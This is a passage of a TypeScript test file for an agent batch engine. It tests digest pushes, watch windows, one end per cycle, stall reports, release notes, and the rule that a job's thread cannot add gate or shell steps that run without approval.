    expect(answer.digests).toEqual({
      a: {
        todos: [
          { content: 'Read the brief', status: 'completed' },
          { content: 'Write the view', status: 'in_progress' }
        ],
        last: 'Wrote the view.'
      },
      r: { state: 'Three sources read, two to go', question: 'Which market first?' },
      x: { failure: 'Rate limited until 14:00', wait: { kind: 'limit' } }
    })
    // Each child's tail was read once; a second board reads nothing.
    expect(h.tailReads.sort()).toEqual(['a', 'r', 'x'])
    await h.digests.board('m', () => state('m'))
    expect(h.tailReads).toHaveLength(3)
  })

  it('handleBatch answers batch.board through the digests, and without them the children and the state alone', async () => {
    const h = board()
    const w = world()
    const b = w.make()
    const withDigests = (await handleBatch({ id: '1', method: 'batch.board', params: { masterId: 'm' } }, b, { batchChildren: () => [...h.sessions.values()].filter((s) => s.masterId === 'm') }, h.digests)) as { result: BatchBoard }
    expect(Object.keys(withDigests.result.digests)).toEqual(['a', 'r', 'x'])
    expect(withDigests.result.state.masterId).toBe('m')
    const bare = (await handleBatch({ id: '2', method: 'batch.board', params: { masterId: 'm' } }, b, w.registry)) as { result: BatchBoard }
    expect(bare.result.children.map((c) => c.id)).toEqual(['a', 'b'])
    expect(bare.result.digests).toEqual({})
    expect(bare.result.state.pending).toEqual(['a', 'b'])
  })

  it("one child's moves inside the window become one push of its new digest; an unchanged digest is never sent", async () => {
    vi.useFakeTimers()
    const h = board()
    await opened(h)
    // Three rows and a meta push for a, inside 250 ms.
    h.todos.set('a', [{ status: 'completed', name: 'Read the brief' }, { status: 'completed', name: 'Write the view' }])
    h.append(h.row('a', 5, { type: 'tool-call', callId: 't2', name: 'TodoWrite', input: {} } as AgentEvent))
    h.append(h.row('a', 6, { type: 'assistant-text', text: 'All done.', delta: false, msgId: 'm2', blockIndex: 0 } as AgentEvent))
    h.append(h.row('a', 7, { type: 'assistant-text', text: 'All', delta: true, msgId: 'm3', blockIndex: 0 } as AgentEvent))
    h.setMeta('a', { activity: 'Running tests' })
    expect(h.pushes).toHaveLength(0)
    vi.advanceTimersByTime(250)
    expect(h.pushes).toEqual([
      {
        masterId: 'm',
        sessionId: 'a',
        digest: {
          todos: [
            { content: 'Read the brief', status: 'completed' },
            { content: 'Write the view', status: 'completed' }
          ],
          last: 'All done.'
        }
      }
    ])
    // A meta push that moves nothing the digest says: nothing goes out.
    h.setMeta('a', { activity: 'Running lint' })
    vi.advanceTimersByTime(250)
    expect(h.pushes).toHaveLength(1)
    // The question answered and the notes' State written: r's digest moves.
    h.append(h.row('r', 8, { type: 'question-resolved', requestId: 'q1' } as unknown as AgentEvent))
    h.writeNotes('r', '## State\n\nFour read\n')
    vi.advanceTimersByTime(250)
    expect(h.pushes.at(-1)).toEqual({ masterId: 'm', sessionId: 'r', digest: { state: 'Four read' } })
  })

  it('answers before a slow tail read resolves, and the digest follows as one push', async () => {
    vi.useFakeTimers()
    const h = board()
    let release!: () => void
    const gate = new Promise<void>((r) => (release = r))
    const slow = new BoardDigests({
      children: (m) => [...h.sessions.values()].filter((s) => s.masterId === m),
      meta: (id) => h.sessions.get(id) ?? null,
      masterOf: (id) => h.sessions.get(id)?.masterId ?? null,
      todos: () => null,
      notesText: () => null,
      readTail: async (id) => {
        await gate
        return h.tails.get(id) ?? []
      },
      watched: () => true
    })
    const got: BoardPush[] = []
    slow.onPush((p) => got.push(p))
    let answered = false
    const answer = slow.board('m', () => state('m')).then((a) => ((answered = true), a))
    await vi.advanceTimersByTimeAsync(0)
    // The read still waits: the answer is in, with what the host held.
    expect(answered).toBe(true)
    expect((await answer).digests).toEqual({ a: {}, r: {}, x: { failure: 'Rate limited until 14:00', wait: { kind: 'limit' } } })
    expect(got).toHaveLength(0)
    release()
    await vi.advanceTimersByTimeAsync(250)
    expect(got).toEqual([
      { masterId: 'm', sessionId: 'a', digest: { last: 'Wrote the view.' } },
      { masterId: 'm', sessionId: 'r', digest: { question: 'Which market first?' } }
    ])
    // Nothing more follows.
    await vi.advanceTimersByTimeAsync(1_000)
    expect(got).toHaveLength(2)
  })

  it("a row that lands while a child's first read is in flight is folded in and pushed once the read is in", async () => {
    vi.useFakeTimers()
    const h = board()
    let release!: () => void
    const gate = new Promise<void>((r) => (release = r))
    const appended = new Set<(r: EventRow) => void>()
    const slow = new BoardDigests({
      children: (m) => [...h.sessions.values()].filter((s) => s.masterId === m),
      meta: (id) => h.sessions.get(id) ?? null,
      masterOf: (id) => h.sessions.get(id)?.masterId ?? null,
      todos: () => null,
      notesText: () => null,
      readTail: async () => {
        await gate
        return []
      },
      watched: () => true,
      onEvent: (l) => {
        appended.add(l)
        return () => appended.delete(l)
      }
    })
    slow.attach()
    const got: BoardPush[] = []
    slow.onPush((p) => got.push(p))
    // A cold board reads the master before it starts the child reads.
    const answer = await slow.board('m', () => state('m'))
    // The row arrives through the registry's listener while the tail read waits.
    for (const l of appended) l(h.row('a', 9, { type: 'assistant-text', text: 'Mid-read.', delta: false, msgId: 'm9', blockIndex: 0 } as AgentEvent))
    expect(answer.digests.a.last).toBeUndefined()
    release()
    await vi.advanceTimersByTimeAsync(250)
    expect(got.find((p) => p.sessionId === 'a')?.digest.last).toBe('Mid-read.')
  })

  it('a thread that joins with no new row (adopted) has its tail read before its first push', async () => {
    vi.useFakeTimers()
    const h = board()
    await h.digests.board('m', () => state('m'))
    // 'y' was another master's; it joins m's batch through a meta push alone.
    h.tails.set('y', [h.row('y', 3, { type: 'assistant-text', text: 'Earlier words.', delta: false, msgId: 'y1', blockIndex: 0 } as AgentEvent)])
    h.setMeta('y', { masterId: 'm' })
    await vi.advanceTimersByTimeAsync(250)
    expect(h.tailReads).toContain('y')
    expect(h.pushes.find((p) => p.sessionId === 'y')).toEqual({ masterId: 'm', sessionId: 'y', digest: { last: 'Earlier words.' } })
  })

  it('nothing is computed or pushed for a master no socket watches', async () => {
    vi.useFakeTimers()
    let watching = false
    const h = board({ watched: () => watching })
    await opened(h)
    h.append(h.row('a', 5, { type: 'assistant-text', text: 'Unseen.', delta: false, msgId: 'm2', blockIndex: 0 } as AgentEvent))
    vi.advanceTimersByTime(1_000)
    expect(h.pushes).toHaveLength(0)
    // The lines still fold, so a watcher that comes back reads them.
    watching = true
    expect((await h.digests.board('m', () => state('m'))).digests.a.last).toBe('Unseen.')
  })

  it('a digest that moved while nobody watched is pushed again when it moves back', async () => {
    vi.useFakeTimers()
    let watching = true
    const h = board({ watched: () => watching })
    await opened(h)
    const said = (seq: number, text: string) => h.append(h.row('a', seq, { type: 'assistant-text', text, delta: false, msgId: `m${seq}`, blockIndex: 0 } as AgentEvent))
    said(5, 'A')
    vi.advanceTimersByTime(250)
    expect(h.pushes.at(-1)?.digest.last).toBe('A')
    // Unwatched, it says B: no push; a new watcher's answer shows B.
    watching = false
    said(6, 'B')
    watching = true
    expect((await h.digests.board('m', () => state('m'))).digests.a.last).toBe('B')
    // Back to A: the push goes out, though A was the last one pushed.
    said(7, 'A')
    vi.advanceTimersByTime(250)
    expect(h.pushes.at(-1)?.digest.last).toBe('A')
    expect(h.pushes.filter((p) => p.sessionId === 'a')).toHaveLength(2)
  })

  it("a socket watches a master for a minute after its batch.board, or while it has the master on screen; never another master's", () => {
    let now = 0
    const focus = new FocusSet({ parentOf: () => null, masterOf: () => null })
    const watch = new BoardWatch(focus, () => now)
    watch.ask(1, 'm')
    expect(watch.isWatching(1, 'm')).toBe(true)
    expect(watch.isWatching(1, 'n')).toBe(false)
    expect(watch.isWatching(2, 'm')).toBe(false)
    expect(watch.watched('m')).toBe(true)
    expect(watch.watched('n')).toBe(false)
    now = BOARD_WATCH_MS - 1
    expect(watch.isWatching(1, 'm')).toBe(true)
    now = BOARD_WATCH_MS
    expect(watch.isWatching(1, 'm')).toBe(false)
    expect(watch.watched('m')).toBe(false)
    // Asking again renews it.
    watch.ask(1, 'm')
    expect(watch.isWatching(1, 'm')).toBe(true)
    // session.focus: a socket with the master on screen watches it with no ask, and only that socket.
    focus.set(2, 'n')
    expect(watch.isWatching(2, 'n')).toBe(true)
    expect(watch.isWatching(1, 'n')).toBe(false)
    expect(watch.watched('n')).toBe(true)
    // Focus on one of the master's children is not the board.
    focus.set(2, 'a')
    expect(watch.isWatching(2, 'n')).toBe(false)
    focus.set(2, null)
    expect(watch.watched('n')).toBe(false)
    watch.drop(1)
    expect(watch.watched('m')).toBe(false)
    // A socket that asked once reads deltas from then on; one that never asked gets the whole state.
    expect(watch.asksBoards(1)).toBe(false)
    watch.ask(3, 'm')
    expect(watch.asksBoards(3)).toBe(true)
    expect(watch.asksBoards(2)).toBe(false)
  })
})

describe('Batches: one end per cycle', () => {
  it('a child that goes idle again with nothing new never re-runs the end; a new landing does', async () => {
    const w = world()
    const b = w.make()
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    await b.review('m')
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    // A retry loop: the child resumes and settles idle again, three times.
    for (let i = 0; i < 3; i++) {
      w.set('a', { status: 'running' })
      await b.review('m')
      expect(b.open('m')).toBe(true)
      w.set('a', { status: 'idle' })
      await b.review('m')
    }
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    expect(w.reports.map((r) => r.status)).toEqual(['done'])
    expect(b.open('m')).toBe(false)
    // A landing opens the next cycle.
    b.landed(w.landed('b'))
    await b.review('m')
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release', 'gate', 'release'])
    expect(w.reports.map((r) => r.status)).toEqual(['done', 'done'])
  })

  it('a failed publish, then a child idling again: no fresh release, no second publish', async () => {
    const w = world()
    const b = w.make()
    b.setRules('m', { steps: [S.land, S.gate, S.release, S.publish] })
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    const review = b.review('m')
    await flush()
    w.publish.finish({ ok: false, exit: 1, version: '1.0.277', text: 'the release checkout has uncommitted changes' })
    await review
    expect(steps(b.get('m')).publish[0]).toBe('failed')
    w.set('a', { status: 'running' })
    await b.review('m')
    w.set('a', { status: 'idle' })
    await b.review('m')
    await flush()
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    expect(w.publish.calls).toHaveLength(1)
    expect(steps(b.get('m')).publish[0]).toBe('failed')
  })

  it('a child that joins after the end opens a cycle, one that leaves does not; a rules call re-runs the end', async () => {
    const w = world()
    const b = w.make()
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    await b.review('m')
    expect(w.runs).toHaveLength(2)
    // b archived: the batch shrinks, nothing runs.
    w.set('b', { archived: true })
    await b.review('m')
    expect(w.runs).toHaveLength(2)
    // A new thread started into the batch (not adopted) runs and settles: the end runs on it.
    w.sessions.set('c', meta('c', { masterId: 'm', createdAt: 9, status: 'running' }))
    await b.review('m')
    w.set('c', { status: 'done' })
    await b.review('m')
    expect(w.runs).toHaveLength(4)
    // His Save of the rules as they stand runs nothing (R1-S2): it only checked them.
    b.setRules('m', {}, 'person')
    await flush()
    await b.review('m')
    expect(w.runs).toHaveLength(4)
    // The master's batch_rules (even the same steps) is the hand re-run.
    b.setRules('m', {}, 'thread')
    await flush()
    await b.review('m')
    expect(w.runs).toHaveLength(6)
  })

  it('archive-children at the end does not start another cycle', async () => {
    const w = world()
    const b = w.make()
    b.setRules('m', { then: 'archive-children' })
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    await b.review('m')
    expect(w.sessions.get('a')?.archived).toBe(true)
    await b.review('m')
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
  })

  it('a row from before the cycle field takes its children as seen: an old batch does not run again on the upgrade', async () => {
    const w = world()
    const b = w.make()
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    await b.review('m')
    b.flush()
    // The stored row as an older build wrote it: no ranChildren.
    const key = [...w.store.settingsWithPrefix('')].find(([, v]) => v.includes('"masterId":"m"'))![0]
    const raw = JSON.parse(w.store.getSetting(key)!)
    delete raw.ranChildren
    w.store.setSetting(key, JSON.stringify(raw))
    const fresh = w.make()
    await fresh.review('m')
    w.set('a', { status: 'running' })
    await fresh.review('m')
    w.set('a', { status: 'idle' })
    await fresh.review('m')
    expect(w.runs).toHaveLength(2)
  })
})

describe('Batches: a child whose turn failed', () => {
  const capped: NonNullable<SessionMeta['failure']> = { kind: 'rate_limited', account: 'acct', summary: 'Usage limit reached on acct', cause: 'the account spent its window' }

  it('idle on a failed turn is not done: it blocks the end as failed, named, the master told once; cleared, the end runs', async () => {
    const w = world()
    const b = w.make()
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    w.set('b', { status: 'idle', failure: capped })
    await b.review('m')
    expect(b.get('m').blocked).toEqual({ sessionId: 'b', why: 'failed' })
    expect(w.runs).toHaveLength(0)
    expect(b.open('m')).toBe(true)
    expect(w.reports.map((r) => r.status)).toEqual(['blocked'])
    expect(w.reports[0].text).toContain('failed: Usage limit reached on acct')
    // It retries and fails again: still blocked, not told twice, nothing tagged.
    w.set('b', { status: 'running', failure: null })
    await b.review('m')
    w.set('b', { status: 'idle', failure: capped })
    await b.review('m')
    expect(w.runs).toHaveLength(0)
    expect(w.reports).toHaveLength(1)
    // A turn that ends well clears the failure: the end runs.
    w.set('b', { status: 'idle', failure: null })
    await b.review('m')
    expect(b.get('m').blocked).toBeNull()
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
  })
})

describe('Batches: a release with nothing new', () => {
  const none = 'nothing to release since release-276 (package.json 1.0.276)'

  it('the release step is skipped with release.ts\'s words, no gate row says passed, and publish takes the existing v1.0.N', async () => {
    const w = world()
    const b = w.make()
    b.setRules('m', { steps: [S.land, S.gate, S.release, S.publish] })
    // With --push the skipped release still pushes the commit it checked, and names it: what the publish ships.
    w.setOutcome((o) => (o.step === 'release' ? { log: `pushed master at ${'c0ffee'.padEnd(40, '0')} and release-276 to origin\n${none}` } : {}))
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    const review = b.review('m')
    await flush()
    expect(steps(b.get('m')).release).toEqual(['skipped', 'nothing to release since release-276'])
    expect(w.publish.calls[0].args.sha).toBe('c0ffee'.padEnd(40, '0'))
    expect(w.publish.calls[0].args.version).toBe('1.0.276')
    expect(w.rows.m.filter((e) => e.type === 'notice' && e.kind === 'gate')).toHaveLength(1)
    w.publish.finish({ ok: true, exit: 0, version: '1.0.276', text: 'Published 1.0.276 in 4m' })
    await review
    expect(steps(b.get('m')).publish[0]).toBe('passed')
    expect(w.reports.at(-1)?.text).toContain('nothing to release since release-276')
  })

  it('a deploy after a skipped release runs (master without a publish), never "needs a release"', async () => {
    const w = world()
    const b = w.make()
    b.setRules('m', { steps: [S.land, S.gate, S.release, S.deploy] })
    // With --push the skipped release still pushes the commit it checked, and names it.
    w.setOutcome((o) => (o.step === 'release' ? { log: `pushed master at ${'c0ffee'.padEnd(40, '0')} and release-276 to origin\n${none}` } : {}))
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    await b.review('m')
    await flush()
    expect(w.deploy.requested).toEqual(['master'])
    expect(steps(b.get('m')).deploy[0]).toBe('running')
  })

  it('batch_gate answers it in words; releaseOutcome reads both lines', async () => {
    const w = world()
    const b = w.make()
    w.setOutcome((o) => (o.step === 'release' ? { log: none } : {}))
    b.landed(w.landed('a'))
    expect((await gateAndReport(w, b)).text).toBe('passed on c0ffee0000 in 1m 12s, nothing to release since release-276')
    expect(releaseOutcome(none)).toEqual({ tag: 'release-276', fresh: false })
    expect(releaseOutcome('released v277 (tag release-277, package.json 1.0.277)')).toEqual({ tag: 'release-277', fresh: true })
    expect(releaseOutcome('stub: release passed on master')).toBeNull()
  })
})

describe('the stall watch', () => {
  const quiet = (w: ReturnType<typeof world>) => {
    const b = w.make()
    // The master watches an open batch: A works, B waits for A, C is done. The
    // engine knows a batch by its row, which the first review of a child's
    // change makes in production (attach); here the read makes it.
    b.get('m')
    return b
  }
  const stalled = () =>
    world({
      children: [
        meta('m', { status: 'watching' }),
        meta('a', { masterId: 'm', createdAt: 2, status: 'running', title: 'A' }),
        meta('b', { masterId: 'm', createdAt: 3, status: 'queued', after: 'a', title: 'B' }),
        meta('c', { masterId: 'm', createdAt: 4, status: 'idle', title: 'C' })
      ]
    })

  it('a batch quiet for half an hour tells the master once, naming every thread with its state and age', () => {
    const w = stalled()
    w.registry.hasCompletedTurn = (id) => id === 'c'
    const b = quiet(w)
    w.tick(29 * 60_000)
    expect(b.checkStalls()).toEqual([])
    w.tick(2 * 60_000)
    expect(b.checkStalls()).toEqual(['m'])
    expect(w.reports).toHaveLength(1)
    expect(w.reports[0]).toMatchObject({ to: 'm', status: 'blocked' })
    // A stall wakes the master but is no outcome: it stays read.
    expect(w.marks).toEqual([])
    expect(w.reports[0].text).toBe(
      '<batch-report>\nNo batch thread has moved for 31 min: "A" (a) working (last event 31 min ago), "B" (b) queued (waiting for "A"), "C" (c) done. (playbook: trouble)\n</batch-report>'
    )
    // Still quiet: told already.
    w.tick(10 * 60_000)
    expect(b.checkStalls()).toEqual([])
    expect(w.reports).toHaveLength(1)
    // The stamp is on the row: a fresh engine over the same store does not repeat it.
    expect(w.make().checkStalls()).toEqual([])
    b.dispose()
  })

  it('a thread moving re-arms the watch: a second quiet stretch is a second report', () => {
    const w = stalled()
    w.registry.hasCompletedTurn = (id) => id === 'c'
    const b = quiet(w)
    w.tick(31 * 60_000)
    expect(b.checkStalls()).toEqual(['m'])
    w.tick(5 * 60_000)
    w.activity.set('a', 1000 + 36 * 60_000)
    expect(b.checkStalls()).toEqual([])
    w.tick(31 * 60_000)
    expect(b.checkStalls()).toEqual(['m'])
    expect(w.reports).toHaveLength(2)
    expect(w.reports[1].text).toContain('"A" (a) working (last event 31 min ago)')
    b.dispose()
  })

  it("a blocked batch is not a stall, nor is a master that is not watching or whose batch is closed", async () => {
    const w = stalled()
    w.registry.hasCompletedTurn = (id) => id === 'c'
    const b = quiet(w)
    w.tick(31 * 60_000)
    w.set('a', { status: 'error' })
    await b.review('m')
    expect(w.reports.map((r) => r.status)).toEqual(['blocked'])
    expect(b.checkStalls()).toEqual([])
    expect(w.reports).toHaveLength(1)
    // Unblocked and quiet, but the master is mid-turn: nothing; watching again: told.
    w.set('a', { status: 'running' })
    await b.review('m')
    w.set('m', { status: 'running' })
    expect(b.checkStalls()).toEqual([])
    w.set('m', { status: 'watching' })
    expect(b.checkStalls()).toEqual(['m'])
    b.dispose()
  })

  it('the timer runs the check and stops with the engine', async () => {
    const w = stalled()
    w.registry.hasCompletedTurn = (id) => id === 'c'
    const b = quiet(w)
    w.tick(31 * 60_000)
    b.startStallWatch(5)
    await until(() => w.reports.length === 1)
    b.dispose()
    w.activity.set('a', 1000 + 31 * 60_000)
    w.tick(31 * 60_000)
    await new Promise((r) => setTimeout(r, 40))
    expect(w.reports).toHaveLength(1)
  })
})

describe('boundNotes', () => {
  it('keeps the title and each subject\'s first line, whole, within the bound, and counts the rest', () => {
    expect(boundNotes('  T  m ', ['a: one\n\nbody', 'b:   two'])).toBe('T m; a: one; b: two')
    const subjects = Array.from({ length: 60 }, (_, i) => `s${i} `.padEnd(3_000, 'x'))
    const out = boundNotes('Master', subjects)
    expect(Buffer.byteLength(out)).toBeLessThanOrEqual(RELEASE_NOTES_MAX)
    const parts = out.split('; ')
    expect(parts[0]).toBe('Master')
    expect(parts.slice(1, -1)).toEqual(subjects.slice(0, parts.length - 2))
    expect(parts.at(-1)).toBe(`… and ${60 - (parts.length - 2)} more`)
    expect(parts.length - 2).toBe(5)
  })

  it('a title past the bound is cut to fit beside the tail; an empty title leads with the subjects', () => {
    const out = boundNotes('t'.repeat(40_000), ['a'], 1_000)
    expect(Buffer.byteLength(out)).toBeLessThanOrEqual(1_000)
    expect(out).toMatch(/^t+; a$/)
    expect(boundNotes('', ['a', 'b'])).toBe('a; b')
  })
})

describe('Batches: a batch that came from a job', () => {
  const JOB = { host: 'env_box', workspaceId: 'job', by: 'thread' as const }
  /** A Work master `m` with one marked code thread `a` in a linked project, and no checkout of its own. */
  const workWorld = () => {
    const w = world({ children: [meta('m', { scope: 'work', projectId: null, threadType: 'chat' }), meta('a', { masterId: 'm', createdAt: 2, linkFrom: JOB })] })
    w.registry.getProject = () => null
    return w
  }

  it("a job's master with no repo of its own: the list is the land step until he writes more; the thread writes none, and lands them all at once if it likes", async () => {
    const w = workWorld()
    const b = w.make()
    const master = w.sessions.get('m')!
    expect(b.rulesTool(master)).toBe('Rules: land as they finish · then notify.')
    expect(b.get('m').steps.map((s) => s.id)).toEqual(['land'])
    expect(b.rulesTool(master, { steps: [S.land, S.gate] })).toMatch(/^refused: "gate" is a gate step, which the app runs with no approval\. In a job's batch only he writes the steps/)
    expect(b.rulesTool(master, { steps: [{ id: 'deploy', name: 'Deploy staging', kind: 'shell', run: 'bun run deploy' }] })).toMatch(/^refused: "deploy" is a shell step/)
    expect(b.rulesTool(master, { startAgainAfter: 20 })).toMatch(/^refused: a job's thread is not started again on another computer yet/)
    // What follows, the summary and how they land are its own.
    expect(b.rulesTool(master, { then: 'archive-children', summary: 'Land on staging, then tell me' })).toMatch(/^Rules set: land as they finish · then archive the children — "Land on staging, then tell me"/)
    expect(b.rulesTool(master, { land: 'all-at-once' })).toMatch(/^Rules set: land all at once/)
    // His press writes any list.
    b.setRules('m', { steps: [S.land, S.gate, S.release] })
    expect(b.rules('m').steps.map((s) => s.kind)).toEqual(['land', 'gate', 'release'])
  })

  /** The same master, its threads in real project rows. */
  const inRepos = (patch: Partial<SessionMeta> = {}, others: SessionMeta[] = []) => {
    const w = world({ children: [meta('m', { scope: 'work', projectId: null, threadType: 'chat', ...patch }), meta('a', { masterId: 'm', createdAt: 2, linkFrom: JOB, projectId: 'p1', status: 'running' }), ...others] })
    w.registry.getProject = (id: string) => ({ id, workspaceId: 'w', name: id, mode: 'local', branch: 'master', cwd: `/repo/${id}`, archived: false, createdAt: 1 }) as never
    return w
  }

  it('a master he started runs the steps he set, in the one repo its batch landed in: at the end, and early with batch_gate, its own notes never used', async () => {
    const w = inRepos()
    const b = w.make()
    const master = w.sessions.get('m')!
    b.setRules('m', { steps: [S.land, S.gate, S.release] })
    await expect(b.gate(master)).resolves.toMatch(/^refused: this batch has landed in no repo, or in more than one/)
    b.landed(w.landed('a', 'link-a'))
    await expect(b.gate(master, { notes: 'buy my coin' })).resolves.toMatch(/^Started: Gate/)
    await until(() => w.runs.length === 2)
    expect(w.runs.map((r) => [r.step, r.cwd])).toEqual([['gate', '/repo/p1'], ['release', '/repo/p1']])
    expect(JSON.stringify(w.runs)).not.toContain('buy my coin')
    await until(() => w.reports.some((r) => r.text.includes('batch_gate')))
    w.runs.length = 0
    b.setRules('m', { steps: [S.land, S.gate] })
    w.set('a', { status: 'done' })
    await b.review('m')
    await until(() => b.get('m').finishedAt != null)
    expect(w.runs.map((r) => [r.step, r.cwd])).toEqual([['gate', '/repo/p1']])
  })

  it('with nothing landed it has no repo and nothing to gate: his steps are skipped and the batch is done', async () => {
    const w = inRepos({}, [])
    w.set('a', { status: 'done' })
    const b = w.make()
    b.setRules('m', { steps: [S.land, S.gate] })
    await b.review('m')
    await until(() => b.get('m').finishedAt != null)
    expect(steps(b.get('m')).gate).toEqual(['skipped', 'nothing landed'])
    expect(w.runs).toEqual([])
    expect(w.reports.map((r) => r.status)).toEqual(['done'])
  })

  it('gates what a master under it landed, in the repo that went to; two repos below it are two', async () => {
    const w = inRepos({}, [meta('sub', { masterId: 'm', startedBy: 'm', isMaster: true, scope: 'work', projectId: null, createdAt: 3 }), meta('b', { masterId: 'sub', createdAt: 4, linkFrom: JOB, projectId: 'p2', status: 'running' })])
    w.set('a', { status: 'done' })
    const b = w.make()
    b.setRules('m', { steps: [S.land, S.gate] })
    b.landed(w.landed('b', 'link-b'))
    await expect(b.gate(w.sessions.get('m')!)).resolves.toMatch(/^Started: Gate/)
    await until(() => w.runs.length === 1)
    expect(w.runs[0].cwd).toBe('/repo/p2')
    b.landed(w.landed('a', 'link-a'))
    await until(() => w.reports.some((r) => r.text.includes('batch_gate')))
    await expect(b.gate(w.sessions.get('m')!)).resolves.toMatch(/^refused: this batch has landed in no repo, or in more than one/)
  })

  it('landed in two repos, a step with no repo of its own to run in fails in words and runs nowhere', async () => {
    const w = inRepos({}, [meta('b', { masterId: 'm', createdAt: 3, linkFrom: JOB, projectId: 'p2' })])
    const b = w.make()
    b.setRules('m', { steps: [S.land, S.gate] })
    b.landed(w.landed('a', 'link-a'))
    b.landed(w.landed('b', 'link-b'))
    w.set('a', { status: 'done' })
    await b.review('m')
    await until(() => w.reports.some((r) => r.status === 'failed'))
    expect(w.runs).toEqual([])
    expect(w.reports.at(-1)!.text).toMatch(/"Gate" has no one repo to run in/)
  })

  it('a branch held for the end counts for the repo its thread opened, and one thread in two repos is two', async () => {
    const at = (id: string) => ({ linkId: id, sector: 'cosmic', workspaceId: id, projectId: id, cwd: `/wt/${id}`, base: `/repo/${id}`, target: 'master', mode: 'write' as const, branch: `tc/link-a-${id}` })
    const openedRepos = [at('p1'), at('p2')]
    const w = inRepos()
    w.set('a', { scope: 'work', projectId: null, linkFrom: undefined, openedRepo: openedRepos[0], openedRepos })
    const landed: string[] = []
    const b = w.make({ landHeld: async (_t, h) => (landed.push(h.cwd), { sha: h.head, merged: true, pushed: false, rebased: false }) })
    const master = w.sessions.get('m')!
    b.setRules('m', { land: 'all-at-once', steps: [S.land, S.gate] })
    expect(b.hold(w.sessions.get('a')!, { cwd: '/repo/p2', branch: 'tc/link-a-p2', target: 'master', push: false, subjects: ['fix'], head: 'c0ffee0000000000000000000000000000000000' })).toBeTruthy()
    w.set('a', { status: 'done' })
    await b.review('m')
    await until(() => b.get('m').finishedAt != null)
    expect(landed).toEqual(['/repo/p2'])
    expect(w.runs.map((r) => [r.step, r.cwd])).toEqual([['gate', '/repo/p2']])
    b.landed({ ...w.landed('a', 'tc/link-a-p1') })
    await expect(b.gate(master)).resolves.toMatch(/^refused: this batch has landed in no repo, or in more than one/)
  })

  it('a master a thread of the job started has neither batch_gate nor deploy_watch nor move_thread; one a master of his started has them', async () => {
    const started = inRepos({ startedBy: 'helper' }, [meta('helper', { scope: 'work' })])
    const b = started.make({ move: vi.fn() })
    const master = started.sessions.get('m')!
    b.setRules('m', { steps: [S.land, S.gate] })
    b.landed(started.landed('a', 'link-a'))
    for (const answer of [await b.gate(master), await b.deployWatchTool(master), await b.moveTool(master, { threadId: 'a', to: 'x' })]) expect(answer).toMatch(/is for a master he started, or one a master of his started; a thread of the job started this one/)
    expect(started.runs).toEqual([])
    const under = inRepos({ startedBy: 'top' }, [meta('top', { scope: 'work', isMaster: true })])
    const c = under.make()
    c.setRules('m', { steps: [S.land, S.gate] })
    c.landed(under.landed('a', 'link-a'))
    await expect(c.gate(under.sessions.get('m')!)).resolves.toMatch(/^Started: Gate/)
    await until(() => under.runs.length === 1)
    // A routine's run, or a starter this host cannot name, is not his.
    for (const patch of [{ routineRunId: 'run' }, { startedBy: 'gone' }, { farStarter: 'clean' as const }]) {
      const r = inRepos(patch)
      const d = r.make()
      await expect(d.gate(r.sessions.get('m')!)).resolves.toMatch(/^refused: batch_gate is for a master he started/)
    }
  })

  it('its end runs with no checkout: the landing closes the land step, nothing is gated, merged or fetched, and the master is told', async () => {
    const w = workWorld()
    const fetched: string[] = []
    const b = w.make({ fetchFastForward: async (cwd) => (fetched.push(cwd), { sha: 'x', merged: false, pushed: false }) })
    b.landed(w.landed('a', 'link-a'))
    await b.review('m')
    expect(steps(b.get('m'))).toEqual({ land: ['passed', '1 of 1 landed'] })
    expect([w.runs, w.merges, fetched]).toEqual([[], [], []])
    expect(w.reports.map((r) => [r.to, r.status])).toEqual([['m', 'done']])
    expect(w.reports[0].text).toContain('The batch is done: 1 of 1 landed.')
    expect(b.open('m')).toBe(false)
  })

  it('a code thread on another host lands there and is counted here: never held, and no checkout here is brought up to origin', async () => {
    const w = workWorld()
    const remote = fakeRemote([far('x1')])
    const fetched: string[] = []
    const b = w.make({ remote, fetchFastForward: async (cwd) => (fetched.push(cwd), { sha: 'x', merged: false, pushed: false }) })
    b.landed(w.landed('a', 'link-a'))
    expect(b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'ask', branch: 'link-x1', target: 'staging', subjects: ['x1: far'] })).toEqual({ hold: false })
    expect(b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'landed', branch: 'link-x1', target: 'staging', subjects: ['x1: far'], sha: 'abc' })).toEqual({ hold: false })
    remote.records[0].status = 'done'
    await b.review('m')
    expect(b.get('m').landed).toEqual(['a', `${MACID}:x1`])
    expect(steps(b.get('m'))).toEqual({ land: ['passed', '2 of 2 landed'] })
    expect(fetched).toEqual([])
  })

  it("a Work master's row kept with the code default (land, gate, release) reads back as the land step alone, once", async () => {
    const w = workWorld()
    w.store.setSetting('batch:m', JSON.stringify({ ...freshRow('m'), armed: false }))
    const b = w.make()
    expect(b.rules('m').steps.map((s) => s.kind)).toEqual(['land'])
    b.landed(w.landed('a', 'link-a'))
    await b.review('m')
    expect(w.runs).toHaveLength(0)
  })

  it('a marked code master starts with the land step alone; only he writes the steps, the thread sets how it lands and what follows', async () => {
    const w = world({ children: [meta('m', { linkFrom: JOB }), meta('a', { masterId: 'm', createdAt: 2, linkFrom: JOB })] })
    const b = w.make()
    const master = w.sessions.get('m')!
    expect(b.rulesTool(master)).toBe('Rules: land as they finish · then notify.')
    const deploy = { id: 'deploy', name: 'Deploy staging', kind: 'shell' as const, run: 'true' }
    expect(b.rulesTool(master, { steps: [S.land, deploy] })).toMatch(/^refused: "deploy" is a shell step, which the app runs with no approval\. In a job's batch only he writes the steps/)
    expect(b.rulesTool(master, { steps: [S.land, S.gate, S.release] })).toMatch(/^refused: "gate" is a gate step/)
